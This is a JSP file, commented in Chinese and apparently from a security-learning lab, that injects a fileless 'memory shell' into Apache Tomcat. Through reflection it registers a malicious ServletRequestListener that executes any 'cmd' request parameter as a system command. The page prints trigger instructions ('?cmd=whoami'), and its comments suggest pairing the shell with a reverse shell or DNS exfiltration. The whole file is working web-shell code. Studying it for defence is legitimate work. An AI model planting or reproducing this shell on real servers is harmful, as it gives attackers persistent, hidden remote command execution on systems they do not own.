<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ page import="java.io.*" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%!
    // ============ 恶意 ServletRequestListener ============
    public class MemListener implements ServletRequestListener {
        public void requestDestroyed(ServletRequestEvent sre) {}
        public void requestInitialized(ServletRequestEvent sre) {
            // 每个请求进来都会触发，检查参数
            HttpServletRequest req = (HttpServletRequest) sre.getServletRequest();
            String cmd = req.getParameter("cmd");
            if (cmd != null) {
                try {
                    Process p = Runtime.getRuntime().exec(cmd);
                    BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                    StringBuffer sb = new StringBuffer();
                    String l;
                    while ((l = r.readLine()) != null) sb.append(l).append("\n");
                    // 注意：Listener 里拿不到 response，exec 是"盲打"，配合外带或写文件
                    // 学习版用 System.out 打印（容器日志可看），或用 Runtime exec 反弹
                    System.out.println("[MemListener exec]\n" + sb);
                } catch (Exception e) { e.printStackTrace(); }
            }
        }
    }
%>
<%
    // ============ Listener 型内存马注入 ============
    // 关键：addApplicationEventListener，把恶意 listener 加进 applicationEventListenersList
    try {
        ServletContext servletContext = request.getServletContext();
        Field appctxField = servletContext.getClass().getDeclaredField("context");
        appctxField.setAccessible(true);
        ApplicationContext applicationContext = (ApplicationContext) appctxField.get(servletContext);
        Field stdctxField = applicationContext.getClass().getDeclaredField("context");
        stdctxField.setAccessible(true);
        StandardContext standardContext = (StandardContext) stdctxField.get(applicationContext);

        MemListener listener = new MemListener();
        standardContext.addApplicationEventListener(listener);

        out.print("✅ Listener 内存马注入成功！<br>");
        out.print("触发方式：任意请求带 <b>?cmd=whoami</b>，结果输出在 Tomcat 容器日志（docker logs）<br>");
        out.print("说明：Listener 是'盲注'场景（拿不到 response），实战常配合反弹 shell 或 DNS 外带");
    } catch (Throwable t) {
        out.print("❌ 注入失败: " + t.getMessage());
        t.printStackTrace(new PrintWriter(out));
    }
%>
